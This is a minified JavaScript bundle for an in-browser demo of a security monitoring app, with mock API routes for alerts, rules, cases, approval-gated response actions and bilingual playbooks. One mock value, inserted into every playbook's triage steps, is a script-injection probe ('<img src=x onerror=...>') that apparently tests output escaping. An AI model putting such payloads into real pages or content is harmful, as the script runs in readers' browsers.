body`,[{path:`steps`,message:`no guide of this case has this step`}]);let{title:s}=t;o.added||i.push(Ml(o.text,{ruleId:e,title:s,part:n},a))}Nl(e,i)})),v.patch(`/api/cases/:id/tasks/:taskId`,({params:e,request:n})=>t(e,n,{schema:ve,action:`case.task`,needs:`open`},(t,{state:n,note:r})=>{let i=me.safeParse(e),a=t.tasks.find(({id:e})=>e===i.data?.taskId);if(a===void 0)return T(404,`Not Found`,`Task not found`);(a.state!==n||a.note!==r)&&(a.state=n,a.note=r,a.endedAt=n===`open`?null:new Date().toISOString(),a.endedBy=n===`open`?null:M(),H(t,{kind:`task`,text:a.text,state:n,note:r}))})),v.post(`/api/cases/:id/runs`,({params:e,request:n})=>t(e,n,{schema:dt,action:`action.ask`,needs:`open`},(e,{actionId:t,target:n,reason:r})=>{let i=wl().find(({id:e,enabled:n})=>e===t&&n);if(i===void 0)return W(`action-off`);let a={kind:i.target,name:n};if(!vt(i.target,n))return T(400,`Bad Request`,`Invalid body`,[{path:`target`,message:`must be an IP address`}]);if(e.runs.some(e=>e.state===`waiting`&&e.action.id===t&&e.target.name===n))return W(`asked-already`);let{id:o,name:s,description:c,host:l,approvers:u}=i,d=Date.now(),f=Qa();e.runs.unshift({id:f,action:{id:o,name:s,description:c,host:l,approvers:u},target:a,reason:r,state:`waiting`,askedAt:new Date(d).toISOString(),askedBy:M(),expiresAt:new Date(d+24*xl).toISOString(),decidedAt:null,decidedBy:null,note:null,endedAt:null,error:null}),H(e,{kind:`asked`,run:f,action:s,target:a,reason:r})})),v.post(`/api/cases/:id/runs/:runId/approve`,({params:e,request:n})=>t(e,n,{schema:nt,action:`action.approve`,needs:`open`},t=>{let n=Pl(t,e);if(n instanceof Response)return n;let r=wl().find(({id:e})=>e===n.action.id);if(r===void 0||!r.enabled)return W(`action-off`);if(Date.parse(r.updatedAt)>Date.parse(n.askedAt))return W(`action-changed`);if(n.action.approvers===`other`&&n.askedBy===M())return W(`own-request`);n.state=`sending`,n.decidedAt=new Date().toISOString(),n.decidedBy=M();let{id:i,target:a}=n;H(t,{kind:`approved`,run:i,action:n.action.name,target:a}),r.lastRun={at:n.decidedAt,state:`done`}})),v.post(`/api/cases/:id/runs/:runId/reject`,({params:e,request:n})=>t(e,n,{schema:nt,action:`action.reject`,needs:`open`},(t,{note:n})=>{let r=Pl(t,e);if(r instanceof Response)return r;ho(t,r,n)})),v.get(`/api/actions`,()=>j()?y.json({items:wl()}):El()),v.post(`/api/actions`,async({request:e})=>{if(!j())return El();let t=qe.safeParse(await O(e));if(!t.success)return E(t.error);let{credentials:n,...r}=t.data;if(wl().length>=30)return Dl(`too-many`);if(Ol(r.name))return Dl(`name-taken`);let i=new Date().toISOString(),a={...r,id:Qa(),enabled:!0,host:new URL(n.url).host,lastRun:null,createdAt:i,updatedAt:i};return Tl(a),kl(`action.create`,a.id,{name:a.name}),y.json({action:a,signingSecret:bl},{status:201})}),v.patch(`/api/actions/:id`,async({params:e,request:t})=>{let n=Al(e);if(n instanceof Response)return n;let r=Ye.safeParse(await O(t));if(!r.success)return E(r.error);let{credentials:i,...a}=r.data;if(a.name!==void 0&&Ol(a.name,n.id))return Dl(`name-taken`);let o={id:n.id,name:a.name??n.name,description:a.description??n.description,target:a.target??n.target,approvers:a.approvers??n.approvers,enabled:a.enabled??n.enabled,host:i===void 0?n.host:new URL(i.url).host,lastRun:n.lastRun,createdAt:n.createdAt,updatedAt:new Date().toISOString()};return Tl(o),kl(`action.update`,o.id,{name:o.name}),y.json({action:o,signingSecret:null})}),v.delete(`/api/actions/:id`,({params:e})=>{let t=Al(e);return t instanceof Response?t:(Sl=wl().filter(({id:e})=>e!==t.id),kl(`action.delete`,t.id,{name:t.name}),new y(null,{status:204}))}),v.post(`/api/actions/:id/test`,({params:e})=>{let t=Al(e);return t instanceof Response?t:(kl(`action.test`,t.id,{name:t.name}),y.json({ok:Cl===null,error:Cl}))})]}var Il=`<img src=x onerror="alert(1)"> Check the parent process.`,Ll={en:{summary:e=>`The rule "${e}" matched. Confirm whether the activity was expected.`,detects:e=>e,matters:`Unexpected activity of this kind often precedes privilege escalation or persistence.`,triage:[`Review the full event and the fields the rule uses.`,Il,`Look for related alerts on the same host within 15 minutes.`],response:[`Confirm with the system owner.`,`Contain the host if the activity is not explained.`],severity:e=>`Level ${e} reflects how specific the rule is.`,noFalsePositives:`Administrative activity.`},es:{summary:e=>`La regla "${e}" coincidió. Confirma si la actividad era esperada.`,detects:()=>`Eventos que coinciden con las condiciones de la regla.`,matters:`Una actividad inesperada de este tipo suele preceder a una escalada de privilegios o a persistencia.`,triage:[`Revisa el evento completo y los campos que usa la regla.`,Il,`Busca alertas relacionadas en el mismo host en 15 minutos.`],response:[`Confirma con el responsable del sistema.`,`Contén el equipo si la actividad no tiene explicación.`],severity:e=>`El nivel ${e} refleja lo específica que es la regla.`,noFalsePositives:`Actividad administrativa.`}};function Rl(e,t){if(e.origin!==`sigmahq`||e.path===`rules/sigma/linux/builtin/lnx_buffer_overflows.yml`)return null;let n=Ll[t];return{ruleId:e.id,lang:t,playbook:{summary:n.summary(e.title),whatItDetects:n.detects(e.description??e.title),whyItMatters:n.matters,triageSteps:[...n.triage],falsePositives:e.falsepositives.length>0?e.falsepositives:[n.noFalsePositives],responseSteps:[...n.response],severityRationale:n.severity(e.level)},rule:{title:e.title,author:e.author,url:e.url,license:e.license},generated:{tool:`content-pack/1`,model:`a-model`,at:`2026-10-26T02:47:30+00:00`,review:`unreviewed`,notice:`AI-generated content. Review it before relying on it.`},ruleChanged:null}}function zl(e,t){let n=performance.now(),r=t.split(`
`),i=e===`linux_auth`?e=>/^\S+\s+\S+\s+\S+[^:]*:/.test(e):e===`sysmon`||e===`windows_event`||e===`journald`||e===`m365_audit`?e=>e.trimStart().startsWith(`{`):e===`syslog`||e===`fortigate`?e=>/^\s*[<{]/.test(e):e===`sysmon_linux`?e=>e.includes(`<Event>`):e=>/^\S+ \S+ \S+ \[[^\]]+\] "/.test(e),a=0,o=0,s=[];return r.forEach((t,n)=>{let r=t.replace(/\r$/,``);r.trim()!==``&&(i(r)?a+=1:(o+=1,s.length<20&&s.push({line:n+1,reason:e===`linux_auth`?`not a syslog line`:`not an access log line`})))}),{accepted:a,rejected:o,rejections:s,alertsCreated:0,alertsUpdated:0,durationMs:Math.round((performance.now()-n)*100)/100,pending:0,late:0}}function Bl(e){return[bi,...Zi(),...wo(e),...yl(e),...Fl(e),...Bs(),...gc(e),...Ha(e),...Ca(),...Qc(e),...nl(e),...jc(e),...aa(),...Lo(),...ic(),v.get(`/api/health`,()=>y.json({status:`ok`,db:`ok`,version:`0.1.0-mock`})),...js(e),v.get(`/api/alerts`,({request:t})=>{let n=tt.safeParse(D(t));return n.success?y.json(vs(e(),n.data)):E(n.error)}),v.get(`/api/alerts/histogram`,({request:t})=>{let n=_t.safeParse(D(t));return n.success?y.json(ys(e(),n.data)):E(n.error)}),v.post(`/api/alerts/bulk`,async({request:t})=>{let n=Qe.safeParse(await O(t));if(!n.success)return E(n.error);let r=new Date().toISOString(),i=0;for(let t of e().alerts)n.data.ids.includes(t.id)&&(Object.assign(t,Ut(t,n.data),{updatedAt:r}),i+=1);return y.json({updated:i})}),v.get(`/api/alerts/:id`,({params:t})=>{let n=_.safeParse(t);if(!n.success)return E(n.error);let r=bs(e(),n.data.id);return r?y.json(r):T(404,`Not Found`,`No such alert.`)}),v.patch(`/api/alerts/:id`,async({params:t,request:n})=>{let r=_.safeParse(t);if(!r.success)return E(r.error);let i=ut.safeParse(await O(n));if(!i.success)return E(i.error);let a=e().alerts.find(e=>e.id===r.data.id);return a?(Object.assign(a,Ut(a,i.data),{updatedAt:new Date().toISOString()}),i.data.note!==void 0&&(a.note=i.data.note),y.json(a)):T(404,`Not Found`,`No such alert.`)}),v.get(`/api/rules`,({request:t})=>{let n=d.safeParse(D(t));return n.success?y.json(xs(e(),n.data)):E(n.error)}),v.get(`/api/rules/:id`,({params:t})=>{let n=Ne.safeParse(t);if(!n.success)return E(n.error);let r=e(),i=r.rules.find(e=>e.id===n.data.id);return i?y.json({rule:i,source:r.ruleSources.get(i.id)??``,waiting:sa(i),own:Nc(i.id)}):T(404,`Not Found`,`No such rule.`)}),v.get(`/api/rules/:id/playbook`,({params:t,request:n})=>{let r=Ne.safeParse(t);if(!r.success)return E(r.error);let i=u.safeParse(D(n));if(!i.success)return E(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return T(404,`Not Found`,`Rule not found`);let o=Rl(a,i.data.lang);return o?y.json(o):T(404,`Not Found`,`No playbook for this rule`)}),v.get(`/api/playbooks/in-short`,({request:t})=>{let n=Me.safeParse(D(t));if(!n.success)return E(n.error);let r=n.data.rules.flatMap(t=>{let r=e().rules.find(({id:e})=>e===t),i=r&&Rl(r,n.data.lang);return i?[{ruleId:t,text:`${i.playbook.summary.split(`. `)[0]}.`}]:[]});return y.json({items:r})}),v.patch(`/api/rules/:id`,async({params:t,request:n})=>{let r=Ne.safeParse(t);if(!r.success)return E(r.error);let i=p.safeParse(await O(n));if(!i.success)return E(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return T(404,`Not Found`,`No such rule.`);let{enabled:o,level:s}=i.data;if(o!==void 0&&(a.enabled=o),s!==void 0){let e=a.authorLevel??a.level;a.level=s??e,a.level===e?delete a.authorLevel:a.authorLevel=e}return y.json(a)}),v.get(`/api/stats/overview`,({request:t})=>{let n=at.safeParse(D(t));return n.success?y.json(ws(e(),n.data)):E(n.error)}),v.get(`/api/attack`,({request:t})=>{let n=et.safeParse(D(t));return n.success?y.json(Ts(e(),n.data)):E(n.error)}),v.get(`/api/coverage`,()=>y.json(ua)),v.post(`/api/ingest/upload`,async({request:e})=>{let t=s.safeParse(D(e));if(!t.success)return E(t.error);if(!(e.headers.get(`content-type`)??``).startsWith(`text/plain`))return T(415,`Unsupported Media Type`,`Send text/plain.`);let n=await e.text();return new TextEncoder().encode(n).length>5242880?T(413,`Payload Too Large`,`The upload limit is 5 MB.`):y.json(zl(t.data.source,n))})]}var Vl;function Hl(){return Vl??=Jr(),Vl}function Ul(e){Vl=e}var Wl=Bl(Hl);function Gl(e,{intervalMs:t=45e3,seed:n=7}={}){let r=_r(n);return n=>{let i=setTimeout(()=>n.onOpen(),0),a=setInterval(()=>{let t=e(),i=x(r,t.alerts.filter(e=>e.level!==`informational`)),a=Date.now(),o=new Date(a).toISOString(),s={...i,id:yr(a,r),status:`new`,resolution:null,note:null,count:1,firstSeen:o,lastSeen:o,createdAt:o,updatedAt:o};t.alerts.unshift(s),t.alertEvents.set(s.id,t.alertEvents.get(i.id)??[]),n.onMessage(`alert.created`,JSON.stringify(s))},t);return{close:()=>{clearTimeout(i),clearInterval(a)}}}}var Kl=[[`Something is trying every page of web-02`,`Algo está probando todas las páginas de web-02`],[`It is our own scanner, which runs once a month. Next time there will be an exception for its address.`,`Es nuestro propio escáner, que corre una vez al mes. La próxima vez habrá una excepción para su dirección.`],[`Somebody got into bastion-01 as deploy`,`Alguien entró a bastion-01 como deploy`],[`I called whoever uses deploy: it was not them.
The account is closed, its keys are changed, and the disk of the machine is being copied.`,`Llamé a quien usa deploy: no fue él.
La cuenta está cerrada, sus claves están cambiadas y se está copiando el disco del equipo.`],[`The same address is on web-01 now. I am looking at what it left there.`,`La misma dirección está ahora en web-01. Estoy viendo qué dejó ahí.`],[`Change the keys of deploy on every server that has them`,`Cambiar las claves de deploy en todos los servidores que las tienen`],[`It had one on six servers. All of them are new.`,`Tenía una en seis servidores. Todas son nuevas.`],[`Look for the same address in the other servers, a week back`,`Buscar la misma dirección en los otros servidores, una semana atrás`],[`It guessed the password of deploy, and hours later it came back through the web.`,`Adivinó la contraseña de deploy, y horas después volvió por la web.`],[`Block an address`,`Bloquear una dirección`],[`The firewall drops what comes from it for a day, and then lets it in again.`,`El firewall descarta lo que viene de ella por un día, y después la deja entrar otra vez.`],[`Disable a user`,`Cerrar la cuenta de un usuario`],[`Closes the account in the directory and ends its sessions. Undo it there.`,`Cierra la cuenta en el directorio y termina sus sesiones. Se deshace ahí.`],[`Security channel`,`Canal de seguridad`],[`On call`,`De guardia`],[`IT manager`,`Jefa de sistemas`],[`Asked the intern team lead to confirm.`,`Le pedí a quien está a cargo de los practicantes que lo confirme.`],[`Password typo during maintenance.`,`Contraseña mal escrita durante el mantenimiento.`],[`Internal QA test of the search template.`,`Prueba interna de calidad de la plantilla de búsqueda.`],[`Blocked 192.0.2.66 at the firewall.`,`Se bloqueó 192.0.2.66 en el firewall.`],[`Quarterly internal vulnerability scan.`,`Escaneo interno de vulnerabilidades de cada trimestre.`],[`Vulnerability scanner of the office: it runs every Monday.`,`Escáner de vulnerabilidades de la oficina: corre cada lunes.`],[`Practice of systems administration, until the term ends.`,`Prácticas de administración de sistemas, hasta que acabe el ciclo.`],[`The databases are being moved.`,`Mudanza de las bases de datos.`],[`Customers and sales`,`Clientes y ventas`],[`Systems`,`Sistemas`],[`Standby database`,`Base de datos de respaldo`],[`Comes and goes`,`Va y viene`],[`Bots that try passwords`,`Bots que prueban contraseñas`],[`Scanner`,`Escáner`],[`List of last year`,`Lista del año pasado`],[`From a forum`,`De un foro`],[`Failed sign-ins`,`Inicios de sesión fallidos`],[`Web errors without the health check`,`Errores web sin la comprobación de estado`],[`Contractor`,`Contratista`],[`Office laptop`,`Laptop de la oficina`]],ql={en:new Map(Kl.map(([e,t])=>[t,e])),es:new Map(Kl)};function Jl(e,t){return typeof t==`string`?ql[e].get(t)??t:Array.isArray(t)?t.map(t=>Jl(e,t)):typeof t!=`object`||!t?t:Object.fromEntries(Object.entries(t).map(([t,n])=>[t,Jl(e,n)]))}var Yl={today:2400,before:2300},Xl=e=>v.get(`${Dt}/rules/:id/playbook`,async({params:t,request:n})=>{let{lang:r}=u.parse(D(n)),i=()=>T(404,`Not Found`,`No playbook for this rule`),a=Hl().rules.find(({id:e})=>e===t.id);if(!a)return i();let o=await e(`/ambar-siem/playbooks/${a.id}.json`);if(!o.ok)return i();let{playbooks:s,generated:c}=await o.json(),{id:l,title:d,author:f,url:p,license:m}=a,h={ruleId:l,lang:r,playbook:s[r],rule:{title:d,author:f,url:p,license:m},generated:c,ruleChanged:null};return y.json(h)}),Zl=e=>v.get(`${Dt}/playbooks/in-short`,async({request:t})=>{let{lang:n,rules:r}=Me.parse(D(t)),i=await e(`/ambar-siem/playbooks/in-short.json`),a=i.ok?await i.json():{},o=r.flatMap(e=>{let t=a[e]?.[n];return t===void 0?[]:[{ruleId:e,text:t}]});return y.json({items:o})});function Ql(e){let t=e.target instanceof Element?e.target.closest(`a[download]`):null;t instanceof HTMLAnchorElement&&t.pathname.startsWith(`/api/`)&&(e.preventDefault(),window.fetch(t.href).then(async e=>{let n=/filename="([^"]+)"/.exec(e.headers.get(`content-disposition`)??``)?.[1],r=e.headers.get(`content-type`)??void 0;e.ok&&Wt(n??t.download,await e.text(),r)}))}async function $l(e){if(!/^application\/json\b/.test(e.headers.get(`content-type`)??``))return e;let{lang:t}=document.documentElement,n=Jl(Vt(t)?t:Ht(),await e.json()),{status:r,headers:i}=e;return new Response(JSON.stringify(n),{status:r,headers:i})}function eu(){Ul(Jr({ordinary:Yl})),di();let e=window.fetch.bind(window),t=[Xl(e),Zl(e),...Wl];return window.fetch=async(n,r)=>{let i=new Request(n,r);if(!new URL(i.url).pathname.startsWith(`/api/`))return e(i);let a=await zt(t,i);return a?$l(a):new Response(null,{status:404})},document.addEventListener(`click`,Ql),Gl(Hl)}export{eu as startDemo};